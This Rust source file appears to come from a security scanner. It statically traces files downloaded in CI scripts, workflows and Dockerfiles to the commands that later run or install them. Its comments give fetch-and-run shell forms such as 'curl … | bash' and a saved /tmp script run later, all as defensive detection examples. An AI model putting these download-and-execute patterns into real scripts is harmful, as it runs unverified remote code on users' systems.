//! Follows downloaded files from the download to the command that runs them.
//!
//! `curl … | bash` is one pipeline and easy to see. Saving the file first and running it
//! afterwards does the same thing in two steps, and the steps can be far apart: in other
//! variables, in a function, in an unpacked archive, or in a later step of the same job.
//!
//! This walks a script once, in order, as a tiny interpreter that only knows about file
//! names: it keeps the value of simple variables and the current directory, expands calls
//! to functions defined in the script, and remembers which files, directories and
//! variables hold downloaded content. Nothing is executed.
//!
//! It does not know which branches run, so it must not trust them to undo anything: a
//! variable set under a condition keeps its earlier values as well, a file downloaded
//! twice may be either version, and a function defined twice may be either one.

use std::cell::Cell;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::sync::{Arc, LazyLock};

use regex::Regex;

use crate::repo::RepoView;

use super::{
    Cmd, MAX_DEPTH, Pipeline, SHELLS, ShellContext, View, Word, basename, inline_code,
    is_assignment, is_interp, lex, looks_like_url, reads_program_from_stdin, view,
};

/// Commands evaluated per script before giving up. Real scripts stay far below this; the
/// limit stops functions that call each other from multiplying without end.
const MAX_COMMANDS: usize = 100_000;
const MAX_CALLS: usize = 12;
/// Longest variable value or path that is tracked.
const MAX_VALUE: usize = 2_000;
/// Most values kept for one variable.
const MAX_VALUES: usize = 8;

#[derive(Debug, Clone)]
struct Download {
    /// Where it came from, with variables filled in. `None` when nothing is known.
    url: Option<String>,
    /// Line of the download, when it is in the script being analyzed.
    line: Option<usize>,
    /// Line the download command is written on: inside the function, for a call.
    written: usize,
    /// Others that may be in the same place: the other branch, or the file before this one
    /// replaced it.
    others: Vec<usize>,
    origin: Origin,
    /// Not a download but something known, which can be followed once it is run.
    local: Option<Local>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
enum Local {
    /// A file of the repository that was copied or printed.
    File(String),
    /// Text that the script itself wrote, as in `echo "curl …" > x.sh`.
    Text(String),
}

/// Where a command is, when that is not the script being analyzed.
#[derive(Debug, Clone, Default)]
struct Origin {
    /// File and line.
    place: Option<(String, usize)>,
    /// The call that led out of the script being analyzed.
    call: Option<Unit>,
}

/// Something of the repository that a script can run.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Unit {
    Script(String),
    Make(String),
    Npm(String),
}

/// A repository file that was run.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub enum Called {
    /// By this interpreter, or directly when it is empty.
    File { path: String, with: String },
    /// A script of a `package.json`.
    Npm { path: String, script: String },
}

/// How a download ends up as a running program.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum Use {
    /// Made executable or put in a directory of programs; it is run somewhere else.
    Installed,
    Run,
}

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
struct Call {
    function: String,
    args: Vec<String>,
    cwd: String,
    stdin: Option<usize>,
}

#[derive(Debug, Clone)]
struct Used {
    /// Found by putting two places together, not by one called file alone.
    joined: bool,
    how: Use,
    origin: Origin,
    line: usize,
    command: String,
}

/// A download that is later run, reported once per download.
#[derive(Debug, Clone)]
pub(super) struct DownloadRun {
    pub url: Option<String>,
    pub line: usize,
    pub written: usize,
    /// The command that runs or installs it.
    pub command: String,
    pub installed_only: bool,
    /// File and line of the download and of the run, when they are in another file.
    pub written_in: Option<(String, usize)>,
    pub run_in: Option<(String, usize)>,
}

/// Downloads known so far. Pass the same value to several [`super::analyze_with`] calls to
/// follow files across scripts that share a file system (steps of a job, `RUN` lines of a
/// Dockerfile, lines of a make recipe).
#[derive(Debug, Default, Clone)]
pub struct Downloads {
    list: Vec<Download>,
    /// Downloaded files and the directories downloaded archives were unpacked into.
    files: HashMap<String, usize>,
    dirs: HashMap<String, usize>,
    /// The entries of `files` whose name is a pattern, and all of them by file name.
    patterns: Vec<(String, usize)>,
    by_name: HashMap<String, usize>,
    /// Downloads already reported, so that each is reported once.
    reported: HashSet<usize>,
    /// Variables written to `$GITHUB_ENV` for later steps.
    exported: HashMap<String, String>,
    /// Files of the repository that were run.
    pub called: BTreeSet<Called>,
}

impl Downloads {
    fn new_script(&mut self) {
        // Lines of an earlier script mean nothing in the next one.
        for d in &mut self.list {
            d.line = None;
            d.written = usize::MAX;
        }
    }

    /// The script just followed is in `file`, not in the one that continues.
    pub fn written_in(&mut self, file: &str, first_line: usize, literal: bool) {
        for d in self.list.iter_mut().filter(|d| d.origin.place.is_none()) {
            if let Some(line) = d.line {
                let line = first_line + if literal { line } else { 0 };
                d.origin.place = Some((file.to_string(), line));
            }
        }
    }

    /// A file fetched by something other than a shell command (`ADD` in a Dockerfile).
    pub fn saved(&mut self, url: &str, to: &str) {
        self.list.push(Download {
            url: Some(url.to_string()),
            line: None,
            written: usize::MAX,
            others: Vec::new(),
            origin: Origin::default(),
            local: None,
        });
        let id = self.list.len() - 1;
        let to = clean(to);
        self.add_file(&format!("{to}/{}", url_file_name(url)), id);
        self.add_file(&to, id);
    }

    /// `new` may have replaced `old`, or not: both can be what is there. Returns whether
    /// that is news.
    fn link(&mut self, new: usize, old: Option<usize>) -> bool {
        match old {
            Some(old) if old != new && !self.list[new].others.contains(&old) => {
                self.list[new].others.push(old);
                true
            }
            Some(_) => false,
            None => true,
        }
    }

    /// Returns whether this says something new.
    fn add_file(&mut self, path: &str, id: usize) -> bool {
        if path.is_empty() || path == "-" || path.starts_with("/dev/") || path.len() > MAX_VALUE {
            return false;
        }
        let old = self.files.insert(path.to_string(), id);
        if old.is_none() && path.contains(['*', '?']) {
            self.patterns.push((path.to_string(), id));
        }
        self.by_name.insert(basename(path), id);
        self.link(id, old)
    }

    fn add_dir(&mut self, path: &str, id: usize) -> bool {
        if path.len() > MAX_VALUE {
            return false;
        }
        let old = self.dirs.insert(path.to_string(), id);
        self.link(id, old)
    }

    fn knows(&self, path: &str) -> bool {
        self.files.contains_key(path) || self.dirs.contains_key(path)
    }

    fn lookup(&self, path: &str) -> Option<usize> {
        if path.is_empty() || path == "-" || path.starts_with("/dev/") {
            return None;
        }
        if let Some(id) = self.files.get(path) {
            return Some(*id);
        }
        // The closest directory above it.
        let mut dir = path;
        loop {
            if let Some(id) = self.dirs.get(dir) {
                return Some(*id);
            }
            match dir.rsplit_once('/') {
                Some((parent, _)) if !parent.is_empty() => dir = parent,
                _ => break,
            }
        }
        if let Some(id) = self.dirs.get("").filter(|_| under(path, "")) {
            return Some(*id);
        }
        // Files saved by pattern (`gh release download -p 'tool-*'`), or `./tool-*/tool`.
        let mut saved = self.patterns.iter();
        if let Some((_, id)) = saved.find(|(f, _)| glob_match(f, path)) {
            return Some(*id);
        }
        if path.contains(['*', '?']) {
            let matching = self.files.iter().filter(|(f, _)| glob_match(path, f));
            return matching.map(|(_, id)| *id).max();
        }
        // `curl -o /tmp/x.sh …`, then `./x.sh` after a directory change we could not follow.
        if !path.contains('/') {
            return self.by_name.get(path).copied();
        }
        None
    }
}

#[derive(Debug, Clone, Default)]
struct State {
    /// Current directory relative to where the script started ("" = unchanged).
    cwd: String,
    /// Values a variable can have. The last one is the most recent.
    vars: HashMap<String, Vec<String>>,
    /// Variables that hold downloaded content or the path of a downloaded file.
    tainted: HashMap<String, usize>,
}

/// The body of a function, with the file it is written in.
#[derive(Debug, Clone)]
struct Function {
    body: Arc<Vec<Pipeline>>,
    file: Option<String>,
    line: usize,
}

pub(super) struct Flow<'a> {
    known: &'a mut Downloads,
    st: State,
    functions: HashMap<String, Vec<Function>>,
    called: HashSet<String>,
    /// Inside a heredoc, which may be text rather than commands.
    quoted: bool,
    /// Functions being called, outermost first.
    calls: Vec<String>,
    budget: Cell<usize>,
    /// Line of the outermost command being evaluated; commands inside functions and
    /// `$(…)` are reported at the line that runs them.
    line: usize,
    /// Line the command being evaluated is written on.
    written: usize,
    repo: Arc<RepoView>,
    /// The repository file being followed, if any, the nesting level of its commands, and
    /// the line before its first one.
    file: Option<String>,
    file_depth: usize,
    first_line: usize,
    /// The file the analyzed script is in.
    home: String,
    /// The call that led out of the analyzed script.
    call: Option<Unit>,
    /// Report what a called file does on its own, too.
    everything: bool,
    /// Commands that `trap` leaves for the end.
    at_exit: Vec<String>,
    /// The arguments of the script, when they are known.
    args: Option<Vec<String>>,
    /// Files and texts that were run, to be followed next.
    run_next: Vec<Local>,
    /// The output of the command being evaluated goes to another command.
    piped: bool,
    uses: HashMap<usize, Used>,
    /// Calls already evaluated, with the amount of knowledge there was at the time. The
    /// same call can only find something new after more has been learned.
    memo: HashMap<Call, (usize, Option<usize>)>,
    learned: usize,
    /// Where functions were defined.
    defined: HashSet<(Option<String>, usize)>,
    seen_values: HashSet<(String, String)>,
}

static FN_PARAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\$(?:\{([0-9@*])(?::?[-=?]([^}]*))?\}|([0-9@*]))").expect("regex")
});
static PARAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\$(?:\{([A-Za-z_][A-Za-z0-9_]*(?:\[@\])?)(?:(:?[-=?+]|##?|%%?|//?)([^}]*))?\}|([A-Za-z_][A-Za-z0-9_]*))",
    )
    .expect("regex")
});
/// The address of the repository the workflow runs in, and nothing that merely names it.
static OWN_REPOSITORY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"^(?:https://(?:[^/@]*@)?github\.com/|git@github\.com:|\$GITHUB_SERVER_URL/)",
        r"\$GITHUB_REPOSITORY(?:\.wiki)?(?:\.git)?/?$"
    ))
    .expect("regex")
});
/// `$(dirname "$0")`, `${BASH_SOURCE[0]%/*}`
static SCRIPT_DIR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r#"\$\(\s*dirname\s+(?:--\s+)?"?\$(?:0|\{0\}|BASH_SOURCE|\{BASH_SOURCE(?:\[0\])?\})"?\s*\)"#,
        r"|\$\{(?:0|BASH_SOURCE(?:\[0\])?)%/\*\}"
    ))
    .expect("regex")
});
static TOP_DIR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\$\(\s*git\s+rev-parse\s+--show-toplevel[^)]*\)").expect("regex")
});
/// `$(cd DIR && pwd)`
static CD_PWD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\$\(\s*cd\s+(?:--\s+)?"?([^"&;()]*?)"?\s*(?:&?>+\s*/dev/null\s*)?&&\s*pwd(?:\s+-[LP])?\s*\)"#)
        .expect("regex")
});
/// Arguments of build tools that are followed by what to run.
const RUNS_NEXT: &[&str] = &[
    "run",
    "exec",
    "build",
    "--script",
    "-C",
    "--directory",
    "--dir",
    "--cwd",
    "--prefix",
    "--manifest-path",
    "--makefile",
    "-f",
    "--file",
    "--build",
    "-S",
    "-P",
];
/// A word that is nothing but one variable, such as `$X` or `${X}`.
static ONLY_VAR: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?").expect("regex"));

/// Programs that matter here and that a function of the same name must not hide.
const REPLACEABLE: &[&str] = &[
    "curl", "wget", "git", "tar", "unzip", "chmod", "mv", "cp", "install", "eval", "source", "tee",
];
/// Commands that take a script as an argument without running it.
const NOT_RUNNERS: &[&str] = &[
    ":",
    "true",
    "false",
    "unset",
    "type",
    "which",
    "command",
    "hash",
    "trap",
    "shellcheck",
    "shfmt",
    "cat",
    "ls",
    "grep",
    "rg",
    "git",
    "rm",
    "test",
    "echo",
    "printf",
    "diff",
    "cmp",
    "sed",
    "awk",
    "head",
    "tail",
    "zip",
    "touch",
    "wc",
    "file",
    "stat",
    "scp",
    "dos2unix",
    "sha256sum",
    "shasum",
    "md5sum",
    "basename",
    "dirname",
    "realpath",
    "readlink",
    "cp",
    "mv",
    "ln",
    "chown",
    "bats",
    "[",
    "[[",
    "gh",
    "jq",
    "tee",
    "export",
];
/// What can follow a value in `[[ … ]]`.
const TEST_OPERATORS: &[&str] = &[
    "==", "=", "!=", "=~", "-eq", "-ne", "-lt", "-le", "-gt", "-ge", "]]", "]",
];
/// Programs whose output does not contain their input.
const DIGESTS: &[&str] = &[
    "sha256sum",
    "sha512sum",
    "sha1sum",
    "shasum",
    "md5sum",
    "b2sum",
    "b3sum",
    "cksum",
    "wc",
    "gpg",
    "cosign",
];
/// Programs that print (a version of) the files they are given.
const PRINTERS: &[&str] = &[
    "cat", "head", "tail", "sed", "awk", "tr", "gunzip", "zcat", "gzip", "xz", "xzcat", "unxz",
    "bzip2", "bzcat", "bunzip2", "zstd", "zstdcat", "base64", "openssl", "tee", "envsubst", "tac",
    "jq", "yq",
];
/// Build tools and package managers run code found in the directory they work in.
const BUILD_TOOLS: &[&str] = &[
    "make", "gmake", "ninja", "cmake", "meson", "npm", "npx", "yarn", "pnpm", "bun", "pip", "pip3",
    "uv", "poetry", "cargo", "go", "gradle", "mvn", "bundle", "rake", "gem", "just", "tox",
];

impl<'a> Flow<'a> {
    pub(super) fn new(known: &'a mut Downloads, ctx: &ShellContext) -> Self {
        known.new_script();
        let mut vars: HashMap<String, Vec<String>> = HashMap::new();
        for (name, value) in ctx.env.iter().chain(&known.exported) {
            if value.contains("${{") {
                continue;
            }
            vars.entry(name.clone()).or_default().push(value.clone());
        }
        Flow {
            known,
            st: State {
                vars,
                cwd: ctx.cwd.clone(),
                ..Default::default()
            },
            repo: ctx.repo.clone(),
            file: None,
            file_depth: 0,
            first_line: 0,
            home: ctx.file.clone(),
            call: None,
            everything: false,
            at_exit: Vec::new(),
            args: None,
            run_next: Vec::new(),
            piped: false,
            functions: HashMap::new(),
            called: HashSet::new(),
            quoted: false,
            calls: Vec::new(),
            budget: Cell::new(MAX_COMMANDS),
            line: 0,
            written: 0,
            uses: HashMap::new(),
            memo: HashMap::new(),
            learned: 0,
            defined: HashSet::new(),
            seen_values: HashSet::new(),
        }
    }

    /// Follow one script. Returns the downloads it runs, and whether it was followed to
    /// the end.
    pub(super) fn run(mut self, script: &str) -> (Vec<DownloadRun>, bool) {
        let args = self.args.take();
        self.script_with(script, args.as_deref(), 0, None);
        for code in std::mem::take(&mut self.at_exit) {
            self.script(&code, 1, None);
        }
        // Functions that are only called from another file still run what they download.
        let mut rest: Vec<_> = self
            .functions
            .iter()
            .filter(|(name, _)| !self.called.contains(*name))
            .map(|(name, bodies)| (name.clone(), bodies.clone()))
            .collect();
        rest.sort_by(|a, b| a.0.cmp(&b.0));
        for f in rest.iter().flat_map(|(_, bodies)| bodies) {
            self.file.clone_from(&f.file);
            self.list(&f.body, 0, None);
        }
        let mut uses: Vec<_> = std::mem::take(&mut self.uses).into_iter().collect();
        // The most recent value of an address comes before its alternatives.
        uses.sort_by_key(|(id, u)| (u.line, std::cmp::Reverse(*id)));
        let mut out = Vec::new();
        for (id, used) in uses {
            let d = &self.known.list[id];
            // What a called file does on its own is reported for that file. That includes
            // running what an earlier call of it left behind.
            if !self.everything && self.alone(&used.origin.call, &d.url) {
                continue;
            }
            if !self.known.reported.insert(id) {
                continue;
            }
            let d = &self.known.list[id];
            out.push(DownloadRun {
                url: d.url.clone(),
                line: d.line.unwrap_or(used.line),
                written: d.written,
                command: used.command,
                installed_only: used.how == Use::Installed,
                written_in: d.origin.place.clone(),
                run_in: used.origin.place.clone(),
            });
        }
        (out, self.budget.get() > 0)
    }

    /// Work costs budget in proportion to its size, so that a script cannot make the scan
    /// slow by repeating something large.
    fn spend(&self, size: usize) {
        self.budget
            .set(self.budget.get().saturating_sub(1 + size / 100));
    }

    /// The variables and the current directory, to be put back later.
    fn save(&self) -> State {
        self.spend(self.st.vars.len() + self.st.tainted.len());
        self.st.clone()
    }

    fn script(&mut self, text: &str, depth: usize, stdin: Option<usize>) -> Option<usize> {
        self.script_with(text, None, depth, stdin)
    }

    /// `given`: the arguments of the script, when it is called with a known set.
    fn script_with(
        &mut self,
        text: &str,
        given: Option<&[String]>,
        depth: usize,
        stdin: Option<usize>,
    ) -> Option<usize> {
        if depth > MAX_DEPTH || self.budget.get() == 0 {
            return None;
        }
        let (mut pls, _, heredocs) = lex(text);
        if let Some(given) = given {
            pls = pls.iter().map(|p| bind(p, given)).collect();
        }
        let out = self.list(&pls, depth, stdin);
        // Heredoc bodies are usually scripts written to a file or fed to a shell.
        let mut bodies: Vec<_> = heredocs.into_iter().collect();
        bodies.sort();
        for ((line, _), body) in bodies {
            let (saved, outer) = (self.save(), self.line);
            let quoted = std::mem::replace(&mut self.quoted, true);
            if depth == 0 {
                self.line = line;
            }
            self.script(&body, depth + 1, None);
            self.st = saved;
            self.line = outer;
            self.quoted = quoted;
        }
        out
    }

    fn list(&mut self, pls: &[Pipeline], depth: usize, stdin: Option<usize>) -> Option<usize> {
        let mut out = None;
        for pl in pls {
            let mut pipe = stdin;
            for (i, cmd) in pl.elems.iter().enumerate() {
                if self.budget.get() == 0 {
                    return out;
                }
                self.spend(0);
                if depth == self.file_depth {
                    self.written = self.first_line + cmd.line;
                    if self.calls.is_empty() {
                        self.line = cmd.line;
                    }
                }
                let fed = if i == 0 { stdin } else { pipe };
                self.piped = i + 1 < pl.elems.len();
                pipe = self.cmd(cmd, depth, fed);
                // Parts of a file come in the order they were written.
                for local in std::mem::take(&mut self.run_next).into_iter().rev() {
                    match local {
                        Local::File(p) => self.repo_script(&p, "sh", &[], false, depth, None),
                        Local::Text(t) => self.script(&t, depth + 1, None),
                    };
                }
            }
            out = pipe.or(out);
        }
        out
    }

    /// Evaluate one command. Returns the download its standard output carries, if any.
    fn cmd(&mut self, cmd: &Cmd, depth: usize, stdin: Option<usize>) -> Option<usize> {
        if cmd.pattern {
            return None;
        }
        if let Some(name) = &cmd.array {
            // `${NAME[@]}` is looked up under the name `NAME[@]`.
            let value = self.st.vars.remove(&format!("{name}[@]"));
            let mut value = value.and_then(|mut v| v.pop()).unwrap_or_default();
            for w in &cmd.words {
                for s in &w.subs {
                    self.sub(s, depth);
                }
                value.push(' ');
                value.push_str(&self.expand(&w.text));
            }
            if value.len() <= MAX_VALUE {
                let value = value.trim().to_string();
                self.st.vars.insert(format!("{name}[@]"), vec![value]);
            }
            return None;
        }
        let mut stdin = stdin;
        for r in &cmd.redirects {
            if r.op == "<" {
                stdin = self.content_of(&r.target, depth).or(stdin);
            } else if r.op == "<<<"
                && let Some(t) = &r.stdin_text
            {
                stdin = self.content_of(t, depth).or(stdin);
            }
        }
        if let Some(group) = &cmd.group {
            if let Some(name) = &cmd.function {
                let bodies = self.functions.entry(name.clone()).or_default();
                let (file, line) = (self.file.clone(), self.first_line + cmd.line);
                if !bodies.iter().any(|f| f.file == file && f.line == line) {
                    bodies.push(Function {
                        body: Arc::new(group.clone()),
                        file,
                        line,
                    });
                    if self.defined.insert((self.file.clone(), line)) {
                        self.learned += 1;
                    }
                }
                return None;
            }
            let cwd = self.st.cwd.clone();
            let out = self.list(group, depth, stdin);
            self.st.cwd = cwd;
            return self.redirect(cmd, out);
        }
        let Some(v) = view(cmd) else {
            for w in cmd.words.iter().filter(|w| is_assignment(&w.text)) {
                self.assign(w, cmd.conditional, depth);
            }
            return None;
        };
        for w in &v.assigns {
            self.assign(w, cmd.conditional, depth);
        }
        let out = self.named(cmd, &v, depth, stdin);
        self.redirect(cmd, out)
    }

    /// Files that the command's output is written to now hold what it printed.
    fn redirect(&mut self, cmd: &Cmd, out: Option<usize>) -> Option<usize> {
        let mut to_file = false;
        for r in &cmd.redirects {
            if r.writes_stdout() && !r.op.starts_with('2') && !r.target.is_empty() {
                to_file = true;
                let p = self.path(&r.target);
                if let Some(id) = out {
                    self.save_as(&r.target, id);
                }
                if p == "$GITHUB_ENV" {
                    // `echo "NAME=value" >> "$GITHUB_ENV"`
                    for w in cmd.words.iter().filter(|w| is_assignment(&w.text)) {
                        if let Some((name, value)) = w.text.split_once('=') {
                            let value = self.expand(value);
                            self.known.exported.insert(name.to_string(), value);
                        }
                    }
                }
                if p == "$GITHUB_PATH" {
                    let shown = shown_words(cmd);
                    for w in cmd.words.iter().skip(1) {
                        // Programs in a directory on `PATH` are run by name later.
                        if let Some(id) = self.taint_in(&w.text) {
                            self.mark(id, Use::Installed, &shown);
                        }
                    }
                }
            }
        }
        if to_file { None } else { out }
    }

    fn named(&mut self, cmd: &Cmd, v: &View, depth: usize, stdin: Option<usize>) -> Option<usize> {
        // `$(…)` and `<(…)` run first, whatever the command is.
        let mut sub_content: Vec<Option<usize>> = Vec::with_capacity(v.args.len());
        let mut args: Vec<String> = Vec::with_capacity(v.args.len());
        let assigning = matches!(
            v.name.as_str(),
            "export" | "declare" | "local" | "readonly" | "typeset"
        );
        for a in &v.args {
            let mut id = None;
            if !(assigning && is_assignment(&a.text)) {
                for s in &a.subs {
                    id = self.sub(s, depth).or(id);
                }
            }
            // `curl "${OPTS[@]}"` and `curl $OPTS` pass several arguments.
            if a.text.starts_with('$') && a.subs.is_empty() {
                let value = self.expand(&a.text);
                if value.contains(' ') && (value.starts_with('-') || a.text.ends_with("[@]}")) {
                    args.extend(value.split_whitespace().map(str::to_string));
                    sub_content.resize(args.len(), None);
                    continue;
                }
            }
            args.push(a.text.clone());
            sub_content.push(id);
        }
        let args: Vec<&str> = args.iter().map(String::as_str).collect();
        // The name itself can be `$TOOL`, `"$DIR/tool"` or `$(find …)`.
        let raw = v.raw_name;
        let shown = shown_words(cmd);
        // In `[[ -z $V || $V == null ]]` or the text of a heredoc, `$V` is not a command.
        let value = self.quoted
            || args.first().is_some_and(|a| TEST_OPERATORS.contains(a))
            || args.last() == Some(&"]]");
        if let Some(inner) = raw.strip_prefix("$(").and_then(|r| r.strip_suffix(')')) {
            let id = self.mentions(inner, depth).filter(|_| !value);
            // In a makefile `$(TOOL)` is a variable, and `curl -o $(TOOL)` a file.
            if let Some(id) = id.or_else(|| self.known.lookup(&self.path(raw))) {
                self.mark(id, Use::Run, &shown);
            }
            self.sub(inner, depth);
            return None;
        }
        let name_text = self.expand(raw);
        if let Some(id) = self.whole_var(raw).filter(|_| !value) {
            self.mark(id, Use::Run, &shown);
            return None;
        }
        // `RUN="bash /tmp/x.sh"; $RUN`
        if raw.starts_with('$') && name_text.contains(' ') {
            let code = format!("{name_text} {}", args.join(" "));
            return self.script(&code, depth + 1, stdin);
        }
        // Not the text of a config file in a heredoc, such as `[host."https://…"]`.
        let path = name_text.contains('/') || self.known.files.contains_key(&name_text);
        let data = name_text.contains("://") || name_text.starts_with('[');
        if path && !data {
            if self.taint_of_path(raw).is_some() {
                self.use_path(raw, Use::Run, &shown);
                return None;
            }
            if let Some(file) = self.repo_file(raw) {
                return self.repo_script(&file, "", &args, false, depth, stdin);
            }
        }
        // `install ci/x.sh /usr/local/bin/x; x`
        if !path
            && let Some(id) = self.known.by_name.get(&name_text).copied()
            && self.known.list[id].local.is_some()
        {
            self.mark(id, Use::Run, &shown);
            return None;
        }
        let name = basename(&name_text);
        // `command foo` is the program, even when a function has the same name.
        let program = cmd.words.iter().any(|w| w.text == "command");
        if let Some(bodies) = self.functions.get(raw).filter(|_| !program).cloned() {
            let out = self.call(raw, &bodies, &args, depth, stdin);
            // A function called `curl` may never have been defined when it runs.
            if !REPLACEABLE.contains(&raw) && !is_interp(raw) {
                return out;
            }
        }

        let command = if name.contains('-') || name.len() == 3 {
            name.to_ascii_lowercase()
        } else {
            name.clone()
        };
        match command.as_str() {
            "cd" | "pushd" => {
                let Some(d) = args.iter().find(|a| !a.starts_with('-')) else {
                    // `cd -`: back to where we were, usually the start.
                    self.st.cwd = String::new();
                    return None;
                };
                let dir = self.path(d);
                if let Some(id) = self.whole_var(d) {
                    self.add_dir(&dir, id);
                }
                self.st.cwd = dir;
                return None;
            }
            "popd" => {
                self.st.cwd = String::new();
                return None;
            }
            "export" | "declare" | "local" | "readonly" | "typeset" => {
                for w in v.args.iter().filter(|w| is_assignment(&w.text)) {
                    self.assign(w, cmd.conditional, depth);
                }
                return None;
            }
            "for" | "select" => {
                // `for f in a b`: the variable has each value in turn.
                if let Some(name) = args.first().filter(|_| args.get(1) == Some(&"in")) {
                    for w in v.args.iter().skip(2) {
                        let word = Word {
                            text: format!("{name}={}", w.text),
                            ..(*w).clone()
                        };
                        self.assign(&word, true, depth);
                    }
                }
                return None;
            }
            "curl" | "wget" | "aria2c" => return self.fetch(&name, &args),
            "gh" if args.windows(2).any(|w| w == ["release", "download"]) => {
                return self.gh_release(&args);
            }
            "git" if args.contains(&"clone") => {
                self.git_clone(&args);
                return None;
            }
            "eval" => {
                let code = args.join(" ");
                let id = sub_content.iter().flatten().next().copied();
                if let Some(id) = id.or_else(|| self.leading_var(&code)) {
                    self.mark(id, Use::Run, &shown);
                }
                return self.script(&code, depth + 1, stdin);
            }
            "chmod" => {
                if args.iter().any(|a| makes_executable(a)) {
                    for a in args.iter().filter(|a| !makes_executable(a)) {
                        self.use_path(a, Use::Installed, &shown);
                    }
                }
                return None;
            }
            "mv" | "cp" | "install" | "ln" | "rsync" => {
                self.copy(&name, &args, &shown);
                return None;
            }
            "tar" | "bsdtar" | "unzip" | "7z" | "7za" | "cpio" | "ar" => {
                return self.unpack(&name, &args, stdin, &shown);
            }
            "gunzip" | "gzip" | "unxz" | "xz" | "bunzip2" | "bzip2" | "unzstd" | "zstd" => {
                self.decompress(&args);
            }
            "tee" => {
                if let Some(id) = stdin {
                    for a in args.iter().filter(|a| !a.starts_with('-')) {
                        self.save_as(a, id);
                    }
                }
                return stdin;
            }
            "find" => {
                let runs = args
                    .iter()
                    .position(|a| matches!(*a, "-exec" | "-execdir" | "-ok"))
                    .and_then(|i| args.get(i + 1..))
                    .is_some_and(|rest| {
                        rest.first()
                            .is_some_and(|c| *c == "{}" || is_interp(&basename(c)))
                            || (rest.first() == Some(&"chmod")
                                && rest.iter().any(|a| makes_executable(a)))
                    });
                if runs
                    && let Some(dir) = args.iter().find(|a| !a.starts_with('-'))
                    && let Some(id) = self.taint_in(dir)
                {
                    self.mark(id, Use::Run, &shown);
                }
                // `find DIR … | xargs bash`
                return args.first().and_then(|a| self.taint_of_path(a));
            }
            "dpkg" | "rpm" | "apt" | "apt-get" | "dnf" | "yum" | "apk" | "zypper" | "installer"
            | "msiexec" => {
                // Installing a package runs its scripts, usually as root.
                for a in &args {
                    if self.names_file(a) {
                        self.use_path(a, Use::Run, &shown);
                    }
                }
                return None;
            }
            // PowerShell.
            "iwr" | "irm" | "invoke-webrequest" | "invoke-restmethod" => {
                return self.ps_fetch(&args);
            }
            "start-process" | "saps" => {
                for a in &args {
                    if self.names_file(a) {
                        self.use_path(a, Use::Run, &shown);
                    }
                }
                return None;
            }
            "iex" | "invoke-expression" => {
                let id = sub_content.iter().flatten().next().copied().or(stdin);
                if let Some(id) = id.or_else(|| args.first().and_then(|a| self.leading_var(a))) {
                    self.mark(id, Use::Run, &shown);
                }
                return None;
            }
            "trap" => {
                self.at_exit.extend(args.first().map(|a| a.to_string()));
                return None;
            }
            "echo" | "printf" => {
                let id = args.iter().find_map(|a| self.whole_var(a));
                let id = id.or_else(|| sub_content.iter().flatten().next().copied());
                let kept = self.piped || cmd.redirects.iter().any(|r| r.writes_stdout());
                if id.is_none() && kept {
                    let words = args
                        .iter()
                        .filter(|a| !matches!(**a, "-e" | "-n" | "%s\\n"));
                    let text = words.copied().collect::<Vec<_>>();
                    // `printf '%s\\n' a b` writes a line for each.
                    let text = text.join(if name == "printf" { "\n" } else { " " });
                    let text = text.replace("\\n", "\n");
                    return (text.contains(' ')).then(|| self.local(Local::Text(text)));
                }
                return id;
            }
            _ => {}
        }

        if is_interp(&name) || name == "source" || name == "." {
            if let Some(code) = inline_code(v) {
                let at = args.iter().position(|a| *a == code);
                let id = at.and_then(|i| sub_content[i]);
                if let Some(id) = id.or_else(|| self.leading_var(code)) {
                    self.mark(id, Use::Run, &shown);
                }
                if SHELLS.contains(&name.as_str()) {
                    return self.script(code, depth + 1, stdin);
                }
                return None;
            }
            if reads_program_from_stdin(v) {
                if let Some(id) = stdin {
                    self.mark(id, Use::Run, &shown);
                }
                return None;
            }
            // `python3 - data.json` runs standard input; the file is only an argument.
            let file = args
                .iter()
                .position(|a| *a == "-" || !a.starts_with('-'))
                .filter(|i| args[*i] != "-");
            if let Some(i) = file {
                match sub_content[i] {
                    Some(id) => self.mark(id, Use::Run, &shown),
                    None => self.use_path(args[i], Use::Run, &shown),
                }
                if let Some(file) = self.repo_file(args[i]) {
                    let source = !is_interp(&name);
                    let with = if source { "sh" } else { &name };
                    return self.repo_script(&file, with, &args[i + 1..], source, depth, stdin);
                }
            }
            return None;
        }
        // `cmake -E` copies and unpacks files.
        if BUILD_TOOLS.contains(&name.as_str()) && args.first() != Some(&"-E") {
            if let Some(id) = self.known.lookup(&self.st.cwd) {
                self.mark(id, Use::Run, &shown);
            }
            self.repo_commands(&name, &args, depth);
            // `make -C DIR`, `go run ./DIR/cmd`, `pip install ./DIR`; other arguments are
            // usually data.
            let mut installing = false;
            for (i, a) in args.iter().enumerate() {
                let (flag, value) = match a.split_once('=') {
                    Some((f, v)) if f.starts_with('-') => (f, v),
                    _ => (if i > 0 { args[i - 1] } else { "" }, *a),
                };
                installing |= matches!(flag, "install" | "add" | "i");
                if (installing || RUNS_NEXT.contains(&flag)) && path_like(value) {
                    self.use_path(value, Use::Run, &shown);
                }
            }
            return None;
        }

        // `xvfb-run ./test.sh`, `docker exec build /work/ci/run.sh`
        if !NOT_RUNNERS.contains(&name.as_str()) {
            let script = args.iter().position(|a| {
                let a = a.trim_start_matches("./");
                a.ends_with(".sh") || a.ends_with(".bash")
            });
            if let Some(i) = script
                && let Some(file) = self.repo_file(args[i])
            {
                self.repo_script(&file, "", &args[i + 1..], false, depth, stdin);
            }
        }

        // Anything else passes its input on, possibly changed.
        if DIGESTS.contains(&name.as_str()) {
            return None;
        }
        if PRINTERS.contains(&name.as_str()) && stdin.is_none() {
            return args
                .iter()
                .filter(|a| !a.starts_with('-'))
                .find_map(|a| self.taint_of_path(a).or_else(|| self.repo_content(a)));
        }
        stdin
    }

